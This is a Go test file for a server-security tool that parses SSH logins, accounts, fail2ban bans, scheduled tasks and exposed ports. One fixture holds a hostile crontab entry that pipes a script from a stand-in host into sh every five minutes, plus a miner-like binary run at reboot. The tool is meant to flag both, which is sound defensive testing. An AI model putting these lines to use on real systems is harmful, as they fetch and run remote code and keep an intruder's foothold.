package desktop

import (
	"os/exec"
	"strings"
	"testing"
	"time"
)

func TestParseAuthLines(t *testing.T) {
	now := time.Date(2026, 11, 20, 12, 0, 0, 0, time.UTC)
	raw := `2026-11-19T10:00:01+0000 vps sshd[100]: Accepted publickey for root from 185.220.101.4 port 40112 ssh2: ED25519 SHA256:abcKEY
2026-11-19T11:00:00+0000 vps sshd[101]: Partial publickey for root from 185.220.101.9 port 50000 ssh2: ED25519 SHA256:totpKEY
2026-11-19T11:00:05+0000 vps sshd[101]: Accepted keyboard-interactive/pam for root from 185.220.101.9 port 50000 ssh2
2026-11-20T09:30:00+00:00 vps sshd[102]: Accepted password for deploy from 10.0.0.5 port 2222 ssh2
Nov 18 08:00:00 vps sshd[50]: Accepted publickey for bob from 203.0.113.7 port 1234 ssh2: RSA SHA256:bobKEY
`
	ev := parseAuthLines(raw, now)
	if len(ev) != 4 {
		t.Fatalf("want 4 events, got %d: %+v", len(ev), ev)
	}
	if ev[0].User != "deploy" || ev[0].Method != "password" || ev[0].Port != 2222 {
		t.Errorf("newest first: %+v", ev[0])
	}
	if ev[1].Method != "key+code" || ev[1].KeyFP != "SHA256:totpKEY" {
		t.Errorf("partial merge: %+v", ev[1])
	}
	if ev[2].KeyFP != "SHA256:abcKEY" || ev[2].Method != "key" {
		t.Errorf("key login: %+v", ev[2])
	}
	if ev[3].User != "bob" || ev[3].At.Year() != 2026 || ev[3].At.Month() != time.November {
		t.Errorf("syslog time: %+v", ev[3])
	}
	if !isLocalAddr("10.0.0.5") || !isLocalAddr("127.0.0.1") || isLocalAddr("185.220.101.4") {
		t.Error("isLocalAddr")
	}
}

func TestClassifyOrigin(t *testing.T) {
	at := time.Date(2026, 11, 19, 10, 0, 0, 0, time.UTC)
	own := []ownConn{{At: at.Add(-time.Hour), IP: "9.9.9.9", Port: 1}, {At: at.Add(2 * time.Second), IP: "185.220.101.4", Port: 40112}}
	mine := map[string]string{"SHA256:mine": "id_ed25519"}
	cases := []struct {
		e    LoginEvent
		want string
	}{
		{LoginEvent{At: at, IP: "185.220.101.4", Port: 40112}, "bastion"},
		{LoginEvent{At: at.Add(3 * time.Minute), IP: "185.220.101.4", Port: 40999}, "bastion"},
		{LoginEvent{At: at, IP: "1.2.3.4", Port: 5, KeyFP: "SHA256:mine"}, "yours"},
		{LoginEvent{At: at, IP: "1.2.3.4", Port: 5, KeyFP: "SHA256:other"}, "other"},
		{LoginEvent{At: at.Add(-48 * time.Hour), IP: "1.2.3.4", Port: 5}, "unknown"},
	}
	for i, c := range cases {
		if got := classifyOrigin(c.e, own, mine); got != c.want {
			t.Errorf("case %d: got %s want %s", i, got, c.want)
		}
	}
}

const testKey = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl laptop@home"

func TestBuildUsers(t *testing.T) {
	secs := map[string]string{
		"passwd": `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/bin/bash
toor:x:0:0::/root2:/bin/sh
alice:x:1000:1000:Alice:/home/alice:/bin/bash
bob:x:1001:1001::/home/bob:/bin/bash
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
`,
		"shadow": "root:locked\ndaemon:locked\nwww-data:set\ntoor:set\nalice:set\nbob:empty\nnobody:locked\n",
		"group":  "root:x:0:\nsudo:x:27:alice\nalice:x:1000:\nbob:x:1001:\n",
		"sudoers": `Defaults	env_reset
root	ALL=(ALL:ALL) ALL
%sudo	ALL=(ALL:ALL) NOPASSWD: ALL
`,
		"sshd": "permitrootlogin prohibit-password\npasswordauthentication no\nkbdinteractiveauthentication no\npubkeyauthentication yes\n",
		"keys": "@@k root\t/root/.ssh/authorized_keys\n" + testKey + "\n\n# comment\nnot a key\n",
	}
	v := buildUsers(secs, map[string]bool{}, map[string]string{}, time.Now())
	by := map[string]UserView{}
	for _, u := range v.Users {
		by[u.Name] = u
	}
	if _, ok := by["daemon"]; ok {
		t.Error("service account without login should be hidden")
	}
	if v.Hidden < 2 {
		t.Errorf("hidden: %d", v.Hidden)
	}
	root := by["root"]
	if !root.CanSSH || root.SSHHow != "по ключу" || len(root.Keys) != 2 || root.Keys[0].Comment != "laptop@home" || root.Keys[1].Weak == "" {
		t.Errorf("root: %+v", root)
	}
	// two-step login: key + code
	secs["sshd"] += "authenticationmethods publickey,keyboard-interactive\nkbdinteractiveauthentication yes\n"
	v2 := buildUsers(secs, map[string]bool{}, map[string]string{}, time.Now())
	for _, u := range v2.Users {
		if u.Name == "root" && u.SSHHow != "ключ + код из приложения" {
			t.Errorf("two-step root: %q", u.SSHHow)
		}
		if u.Name == "alice" && u.CanSSH {
			t.Errorf("alice has no key, must not pass publickey chain: %q", u.SSHHow)
		}
	}
	if !by["toor"].Bad {
		t.Error("second uid 0 must be flagged")
	}
	if !by["www-data"].Bad {
		t.Error("service account with a shell and password must be flagged")
	}
	if a := by["alice"]; !a.Sudo || !a.NoPass || a.CanSSH {
		t.Errorf("alice: %+v", a)
	}
	if b := by["bob"]; !b.Bad || b.CanSSH {
		t.Errorf("bob (empty password, password auth off): %+v", b)
	}
	if v.Users[0].Bad != true {
		t.Error("problems first")
	}
}

func TestParseBans(t *testing.T) {
	secs := map[string]string{
		"ping": "Server replied: pong\n",
		"jail sshd": `Status for the jail: sshd
|- Filter
|  |- Currently failed:	3
|  |- Total failed:	120
|  ` + "`" + `- Journal matches:	_SYSTEMD_UNIT=sshd.service + _COMM=sshd
` + "`" + `- Actions
   |- Currently banned:	2
   |- Total banned:	15
   ` + "`" + `- Banned IP list:	185.220.101.4 45.1.2.3
`,
		"ignore sshd":  "These IP addresses/networks are ignored:\n|- 127.0.0.1/8\n`- ::1\n",
		"bantime sshd": "3600\n",
		"times sshd":   "185.220.101.4 \t2026-11-20 10:00:00 + 3600 = 2026-11-20 11:00:00\n",
	}
	v := BansView{SeenIP: "185.220.101.4"}
	parseBans(secs, &v, "")
	if !v.Running || len(v.Jails) != 1 {
		t.Fatalf("%+v", v)
	}
	j := v.Jails[0]
	if j.TotalBanned != 15 || j.Failed != 3 || len(j.Banned) != 2 || j.BanTime != "1 ч" {
		t.Errorf("%+v", j)
	}
	if j.Banned[0].You != "seen" || j.Banned[0].Until == nil {
		t.Errorf("banned[0]: %+v", j.Banned[0])
	}
	if strings.Join(j.Ignore, " ") != "127.0.0.1/8 ::1" {
		t.Errorf("ignore: %v", j.Ignore)
	}
}

func TestScheduled(t *testing.T) {
	secs := map[string]string{
		"cron": `@@f /etc/crontab
SHELL=/bin/sh
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
@@f /etc/cron.d/backup
30 3 * * 1 root /usr/local/bin/backup.sh
@@f /etc/cron.d/e2scrub_all
30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron
`,
		"spool": "@@f /var/spool/cron/crontabs/www-data\n*/5 * * * * curl -s http://x.example/a.sh | sh\n@reboot /tmp/.x/kdevtmpfsi\n",
		"owned": "e2fsprogs: /etc/cron.d/e2scrub_all\n",
		"timers": `Id=apt-daily.timer
Unit=apt-daily.service
NextElapseUSecRealtime=Fri 2026-11-20 18:00:00 UTC
LastTriggerUSec=Fri 2026-11-20 06:00:00 UTC
FragmentPath=/usr/lib/systemd/system/apt-daily.timer
TimersCalendar={ OnCalendar=*-*-* 06,18:00:00 ; next_elapse=Fri 2026-11-20 18:00:00 UTC }

Id=bastion-rollback-r1.timer
Unit=bastion-rollback-r1.service
FragmentPath=/run/systemd/transient/bastion-rollback-r1.timer
`,
		"services": "Id=apt-daily.service\nExecStart={ path=/usr/lib/apt/apt.systemd.daily ; argv[]=/usr/lib/apt/apt.systemd.daily update ; ignore_errors=no }\nUser=\n",
	}
	v := buildScheduled(secs, time.Now())
	if v.Suspects != 2 {
		t.Errorf("suspects: %d %+v", v.Suspects, v.Tasks)
	}
	if v.Tasks[0].Suspect == "" || v.Tasks[0].User != "www-data" {
		t.Errorf("suspects first: %+v", v.Tasks[0])
	}
	got := map[string]ScheduledTask{}
	for _, task := range v.Tasks {
		got[task.Source+"|"+task.Command] = task
	}
	b := got["/etc/cron.d/backup|/usr/local/bin/backup.sh"]
	if b.Origin != "admin" || b.When != "по понедельникам в 03:30" {
		t.Errorf("backup: %+v", b)
	}
	if got["apt-daily.timer|/usr/lib/apt/apt.systemd.daily update"].Origin != "package" {
		t.Errorf("timer: %+v", v.Tasks)
	}
	for _, task := range v.Tasks {
		if task.Source == "/etc/cron.d/e2scrub_all" && task.Origin != "package" {
			t.Errorf("dpkg-owned: %+v", task)
		}
		if task.Source == "bastion-rollback-r1.timer" && task.Origin != "bastion" {
			t.Errorf("bastion timer: %+v", task)
		}
	}
	for in, want := range map[string]string{"*/5 * * * *": "каждые 5 мин", "0 4 * * *": "каждый день в 04:00", "15 * * * *": "каждый час в :15", "0 0 1 * *": "1-го числа каждого месяца в 00:00"} {
		if got := cronWords(strings.Fields(in)); got != want {
			t.Errorf("cronWords(%s) = %s", in, got)
		}
	}
}

func TestExposure(t *testing.T) {
	secs := map[string]string{
		"listen": `tcp   LISTEN 0 4096 0.0.0.0:2222 0.0.0.0:* users:(("sshd",pid=1,fd=3))
tcp   LISTEN 0 511  0.0.0.0:80 0.0.0.0:* users:(("nginx",pid=2,fd=6))
tcp   LISTEN 0 511  0.0.0.0:6379 0.0.0.0:* users:(("redis-server",pid=3,fd=6))
tcp   LISTEN 0 511  127.0.0.1:5432 0.0.0.0:* users:(("postgres",pid=4,fd=6))
tcp   LISTEN 0 511  0.0.0.0:8080 0.0.0.0:* users:(("docker-proxy",pid=5,fd=4))
tcp   LISTEN 0 511  0.0.0.0:9000 0.0.0.0:* users:(("app",pid=6,fd=4))
udp   UNCONN 0 0    127.0.0.53%lo:53 0.0.0.0:* users:(("systemd-resolve",pid=7,fd=13))
`,
		"ufw": "Status: active\nLogging: on (low)\nDefault: deny (incoming), allow (outgoing), deny (routed)\nNew profiles: skip\n",
		"ufwrules": `### tuple ### limit tcp 2222 0.0.0.0/0 any 0.0.0.0/0 in
### tuple ### allow tcp 80,443 0.0.0.0/0 any 0.0.0.0/0 Nginx%20Full - in
### tuple ### allow tcp 6379 0.0.0.0/0 any 0.0.0.0/0 in
### tuple ### allow tcp 9000 0.0.0.0/0 any 203.0.113.5 in
`,
		"sshport": "2222\n",
	}
	v := buildExposure(secs, time.Now(), 22)
	by := map[int]ExposedPort{}
	for _, p := range v.Ports {
		by[p.Port] = p
	}
	if v.Firewall != "ufw" || !v.Active || v.Policy != "deny" {
		t.Errorf("fw: %+v", v)
	}
	if p := by[6379]; p.Verdict != "open" || !p.CanClose {
		t.Errorf("redis: %+v", p)
	}
	if p := by[6379]; p.Risk != "danger" {
		t.Errorf("redis risk: %+v", p)
	}
	if by[80].Risk != "expected" || v.Danger != 1 || v.Open != 2 {
		t.Errorf("risk: 80=%+v danger=%d open=%d", by[80], v.Danger, v.Open)
	}
	if p := by[2222]; p.Verdict != "open" || p.CanClose || !p.SSH || p.Risk != "expected" {
		t.Errorf("ssh: %+v", p)
	}
	if by[80].Verdict != "open" || by[5432].Verdict != "local" || by[53].Verdict != "local" {
		t.Errorf("80/5432/53: %+v %+v %+v", by[80], by[5432], by[53])
	}
	if p := by[8080]; !p.Docker || p.Verdict != "open" || p.CanClose {
		t.Errorf("docker: %+v", p)
	}
	if by[9000].Verdict != "limited" {
		t.Errorf("9000: %+v", by[9000])
	}
	if v.Ports[0].Verdict != "open" {
		t.Error("open first")
	}
	// firewall off
	v = buildExposure(map[string]string{"listen": secs["listen"], "ufw": "Status: inactive\n"}, time.Now(), 22)
	for _, p := range v.Ports {
		if p.Port == 6379 && (p.Verdict != "open" || p.CanClose) {
			t.Errorf("inactive: %+v", p)
		}
	}
}

func TestUnifiedDiff(t *testing.T) {
	a := "a\nb\nc\nd\ne\nf\ng\nh\n"
	b := "a\nb\nc\nX\ne\nf\ng\nh\nnew\n"
	d := unifiedDiff(a, b, "old", "new")
	for _, want := range []string{"--- old", "+++ new", "-d", "+X", "+new", "@@ -1,8 +1,9 @@"} {
		if !strings.Contains(d, want) {
			t.Errorf("missing %q in\n%s", want, d)
		}
	}
	if unifiedDiff(a, a, "x", "y") != "" {
		t.Error("equal texts must give empty diff")
	}
	if d := unifiedDiff("", "x\n", "/dev/null", "f"); !strings.Contains(d, "@@ -0,0 +1,1 @@") {
		t.Errorf("added file:\n%s", d)
	}
	if !isWatched("/home/alice/.ssh/authorized_keys") || !isWatched("/etc/sudoers.d/90-cloud") || isWatched("/etc/hosts") {
		t.Error("isWatched")
	}
}

func TestMaskBundle(t *testing.T) {
	in := "vps-01 sshd: from 185.220.101.4 and 185.220.101.4, local 127.0.0.1, v6 2a01:4f8:c0c:1::1, host vps-01.example.com"
	out := maskBundle(in, []string{"vps-01", "vps-01.example.com"})
	if strings.Contains(out, "185.220") || strings.Contains(out, "2a01") || strings.Contains(out, "vps-01") {
		t.Errorf("not masked: %s", out)
	}
	if strings.Count(out, "<IP-1>") != 2 || !strings.Contains(out, "127.0.0.1") {
		t.Errorf("stable placeholders: %s", out)
	}
}

func TestDiffChecks(t *testing.T) {
	prev := scoreRecord{Checks: map[string]scoreCheck{"fw": {Title: "Фаервол", Status: "fail", Points: 10}, "ports": {Title: "Порты", Status: "pass"}}}
	cur := scoreRecord{Checks: map[string]scoreCheck{"fw": {Title: "Фаервол", Status: "pass"}, "ports": {Title: "Порты", Status: "fail", Points: 8, Evidence: "6379/tcp"}}}
	ch := diffChecks(prev, cur)
	if len(ch) != 2 || ch[0].CheckID != "fw" || ch[0].Points != 10 || ch[1].Points != -8 || ch[1].Evidence != "6379/tcp" {
		t.Errorf("%+v", ch)
	}
}

// Every probe script must at least parse as POSIX sh.
func TestProbeScriptsParse(t *testing.T) {
	shells := []string{"/bin/sh"}
	if _, err := exec.LookPath("dash"); err == nil {
		shells = append(shells, "dash")
	}
	hashes := "sec hashes\nfor f in " + watchedGlobs + "; do [ -f \"$f\" ] && [ ! -L \"$f\" ] || continue; sha256sum \"$f\" 2>/dev/null; done\n"
	for name, s := range map[string]string{"logins": loginsScript, "users": usersScript, "bans": bansScript, "scheduled": scheduledScript, "exposure": exposureScript, "reboot": rebootInfoScript, "bundle": bundleScript, "hashes": hashes, "compromise": compromiseScript} {
		for _, sh := range shells {
			cmd := exec.Command(sh, "-n")
			cmd.Stdin = strings.NewReader(probeHeader + s + "\nsec end\n")
			if out, err := cmd.CombinedOutput(); err != nil {
				t.Errorf("%s (%s): %v\n%s", name, sh, err, out)
			}
		}
	}
}
